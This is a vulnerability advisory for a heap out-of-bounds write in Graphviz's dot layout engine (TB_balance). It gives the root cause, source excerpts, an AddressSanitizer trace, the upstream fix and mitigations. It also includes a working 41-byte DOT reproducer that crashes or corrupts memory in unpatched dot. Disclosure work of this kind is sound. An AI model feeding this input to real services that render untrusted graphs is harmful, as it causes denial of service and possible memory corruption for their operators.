# Graphviz: Heap Out-of-Bounds Write in `TB_balance()` via Conflicting Rank Constraints

- **Advisory ID:** MCSAID-2025-021
- **CVE ID:** [CVE-2025-71484](https://www.cve.org/CVERecord?id=CVE-2025-71484)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds write leading to denial of service and potential memory corruption
- **Current state:** Fix committed upstream (`main`), not yet part of a release – Graphviz 16.1.3 (latest) is affected
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz through 16.1.3 contains a heap out-of-bounds write in the network simplex code of the `dot` layout engine. When a `rank=min` or `rank=source` subgraph shares a node with a `rank=max` or `rank=sink` subgraph, the two rank sets are merged and the same node set is constrained to both the first and the last rank. The auxiliary edges added for these constraints form a cycle, ranking fails with `trouble in init_rank`, and layout continues with meaningless rank values. `TB_balance()` (`lib/common/ns.c`) then uses such a rank as an index into a heap array that is sized for the valid rank range only.

A 41-byte DOT file is sufficient to trigger the out-of-bounds access. A fix exists in the upstream `main` branch but is not yet contained in any release.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz <= 16.1.3 (latest release at the time of writing) | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| git `main` from commit `4807dd7388fa` (2026-12-13) | Fixed (not yet released) |

The CVE record lists all Graphviz versions up to and including 16.1.3 as affected. According to the upstream analysis the faulty logic dates back to the initial revision of the code. Graphs that use `newrank=true` take a different ranking path and are not affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it increment a 4-byte counter outside the bounds of a heap allocation. The index is a rank value left behind by a failed ranking pass and is not validated. This crashes the process (denial of service) or corrupts adjacent heap memory, with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 41 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

Nodes of `rank=min`/`source` and `rank=max`/`sink` subgraphs are collapsed into union-find sets whose leaders are recorded in `GD_minset` and `GD_maxset`. If both kinds of subgraph contain the same node (or are joined by a `rank=same` set), `collapse_rankset()` merges them into a single set, so both leaders are the same node. `minmax_edges()` and `minmax_edges2()` do not expect this:

`lib/dotgen/rank.c` ([Graphviz 16.1.3, lines 396–417](https://gitlab.com/graphviz/graphviz/-/blob/16.1.3/lib/dotgen/rank.c#L396-L417)):

```c
static int minmax_edges2(graph_t *g, point slen) {
  node_t *n;
  edge_t *e = 0;

  if (GD_maxset(g) || GD_minset(g)) {
    for (n = agfstnode(g); n; n = agnxtnode(g, n)) {
      if (n != UF_find(n))
        continue;
      if (ND_out(n).size == 0 && GD_maxset(g) && n != GD_maxset(g)) {
        e = virtual_edge(n, GD_maxset(g), NULL);
        ED_minlen(e) = slen.y;
        ED_weight(e) = 0;
      }
      if (ND_in(n).size == 0 && GD_minset(g) && n != GD_minset(g)) {
        e = virtual_edge(GD_minset(g), n, NULL);
        ED_minlen(e) = slen.x;
        ED_weight(e) = 0;
      }
    }
  }
  return e != 0;
}
```

`minmax_edges2()` runs after the graph has been made acyclic. It adds an edge from every sink to the max set and from the min set to every source. When both sets are the same node, these edges close a cycle. Network simplex cannot rank a cyclic graph; `init_rank()` reports `trouble in init_rank` and leaves the nodes with rank values that do not describe a valid ranking.

`TB_balance()` then counts the nodes per rank in an array that has `Maxrank + 1` elements:

`lib/common/ns.c` ([Graphviz 16.1.3, lines 890–894](https://gitlab.com/graphviz/graphviz/-/blob/16.1.3/lib/common/ns.c#L890-L894)):

```c
  const int Maxrank = scan_and_normalize(ctx);

  /* find nodes that are not tight and move to less populated ranks */
  assert(Maxrank >= 0);
  int *nrank = gv_calloc((size_t)Maxrank + 1, sizeof(int));
```

`lib/common/ns.c` ([Graphviz 16.1.3, lines 917–921](https://gitlab.com/graphviz/graphviz/-/blob/16.1.3/lib/common/ns.c#L917-L921)):

```c
  for (size_t i = 0; i < LIST_SIZE(&Tree_node); i++) {
    node_t *const n = LIST_GET(&Tree_node, i);
    if (ND_node_type(n) == NORMAL)
      nrank[ND_rank(n)]++;
  }
```

With a node rank greater than `Maxrank`, `nrank[ND_rank(n)]++` reads and writes past the end of the allocation.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_03.dot`, reported in [#2745](https://gitlab.com/graphviz/graphviz/-/issues/2745)):

```dot
digraph{{rank=min 00}{rank=max 00}->1->0}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_03.dot <<'EOF'
ZGlncmFwaHt7cmFuaz1taW4gMDB9e3Jhbms9bWF4IDAwfS0+MS0+MH0=
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_03.dot
```

### ASan output

```
Error: trouble in init_rank
	00 1
	1 1
	0 1
=================================================================
==2018964==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x502000043fd8 at pc 0x5ae9461a13c0 bp 0x7ffc0f66d100 sp 0x7ffc0f66d0f0
READ of size 4 at 0x502000043fd8 thread T0
    #0 0x5ae9461a13bf in TB_balance /htp/graphviz/graphviz-git/lib/common/ns.c:833
    #1 0x5ae9461a13bf in rank2 /htp/graphviz/graphviz-git/lib/common/ns.c:966
    #2 0x5ae9461a3e71 in rank /htp/graphviz/graphviz-git/lib/common/ns.c:996
    #3 0x5ae946048131 in rank1 /htp/graphviz/graphviz-git/lib/dotgen/rank.c:453
    #4 0x5ae9460491ab in dot1_rank /htp/graphviz/graphviz-git/lib/dotgen/rank.c:513
    #5 0x5ae94604c865 in dot_rank /htp/graphviz/graphviz-git/lib/dotgen/rank.c:525
    #6 0x5ae946007776 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:304
    #7 0x5ae946008896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #8 0x5ae946008896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #9 0x5ae94613c408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #10 0x5ae946005834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #11 0x789bac82a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #12 0x789bac82a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #13 0x5ae946005604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x502000043fd8 is located 0 bytes after 8-byte region [0x502000043fd0,0x502000043fd8)
allocated by thread T0 here:
    #0 0x789bad4fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x5ae9461a04dd in gv_calloc ../../lib/util/alloc.h:36
    #2 0x5ae9461a04dd in TB_balance /htp/graphviz/graphviz-git/lib/common/ns.c:779
    #3 0x5ae9461a04dd in rank2 /htp/graphviz/graphviz-git/lib/common/ns.c:966
    #4 0x5ae9461a3e71 in rank /htp/graphviz/graphviz-git/lib/common/ns.c:996
    #5 0x5ae946048131 in rank1 /htp/graphviz/graphviz-git/lib/dotgen/rank.c:453
    #6 0x5ae9460491ab in dot1_rank /htp/graphviz/graphviz-git/lib/dotgen/rank.c:513
    #7 0x5ae94604c865 in dot_rank /htp/graphviz/graphviz-git/lib/dotgen/rank.c:525
    #8 0x5ae946007776 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:304
    #9 0x5ae946008896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #10 0x5ae946008896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #11 0x5ae94613c408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #12 0x5ae946005834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #13 0x789bac82a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #14 0x789bac82a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #15 0x5ae946005604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/common/ns.c:833 in TB_balance
==2018964==ABORTING
```

AddressSanitizer reports the fault as a 4-byte read directly behind the 8-byte `nrank` array (two `int` elements, i.e. `Maxrank == 1`). The faulting statement is an increment, so on a build without AddressSanitizer the read is followed by a write to the same out-of-bounds location.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix detects that the min and max sets have been merged and keeps the set on the first rank only, with a warning, so that no cycle is created:

```diff
--- a/lib/dotgen/rank.c
+++ b/lib/dotgen/rank.c
@@ -392,6 +392,17 @@ static point minmax_edges(graph_t *g) {
   if (GD_maxset(g) != NULL)
     GD_maxset(g) = UF_find(GD_maxset(g));
 
+  // If the sets share a node or are joined by a `rank=same`, they have been
+  // merged into one, which cannot be on both the first and last rank. Keep it
+  // on the first. Otherwise `minmax_edges2` would add edges both from and to
+  // it, creating a cycle.
+  if (GD_minset(g) != NULL && GD_minset(g) == GD_maxset(g)) {
+    agwarningf("%s is constrained to both the first and last rank, using the "
+               "first\n",
+               agnameof(GD_minset(g)));
+    GD_maxset(g) = NULL;
+  }
+
   if ((n = GD_maxset(g))) {
     slen.y = ND_ranktype(GD_maxset(g)) == SINKRANK;
     while ((e = ND_out(n).list[0])) {
```

The commit is on the upstream `main` branch and is listed in the changelog under the unreleased 17.0.0 section: "dot no longer fails with “trouble in init_rank” or overflows a heap buffer in `TB_balance` when a `rank=min` or `rank=source` subgraph shares a node with a `rank=max` or `rank=sink` subgraph. It now warns and places the nodes of both on the first rank. #2745". At the time of writing, no released version contains it.

- Upstream fix: [`4807dd7388fa`](https://gitlab.com/graphviz/graphviz/-/commit/4807dd7388fa90dc071f88759f5fdede7b0f35ab) – dotgen minmax_edges: fix: do not put one set on both the first and last rank

---

## Recommendations

- Apply upstream commit `4807dd7388fa` to your Graphviz build, or upgrade to the first release that contains it (the fix is listed under the unreleased 17.0.0 section of the upstream changelog).
- Distribution maintainers should consider backporting the fix, as Graphviz 16.1.3 and earlier are affected.
- As a stop-gap for trusted pipelines, the message `trouble in init_rank` on standard error indicates that a graph hit this condition.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2745)
- 2026-12-13 – Fix committed upstream (`4807dd73`)
- 2026-12-16 – Issue #2745 closed
- 2026-12-17 – CVE-2025-71484 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2745 – AddressSanitizer: heap-buffer-overflow lib/common/ns.c:833 in TB_balance](https://gitlab.com/graphviz/graphviz/-/issues/2745)
- Upstream fix: [dotgen minmax_edges: fix: do not put one set on both the first and last rank](https://gitlab.com/graphviz/graphviz/-/commit/4807dd7388fa90dc071f88759f5fdede7b0f35ab)
- CVE record: [CVE-2025-71484](https://www.cve.org/CVERecord?id=CVE-2025-71484)
- VulnCheck advisory: [Graphviz through 16.1.3 Heap Out-of-Bounds Write in TB_balance](https://www.vulncheck.com/advisories/graphviz-through-16.1.3-heap-out-of-bounds-write-in-tb-balance)
- Marlink Cyber Security Advisory: [MCSAID-2025-021](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-021-graphviz-heap-out-of-bounds-write-tb-balance.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
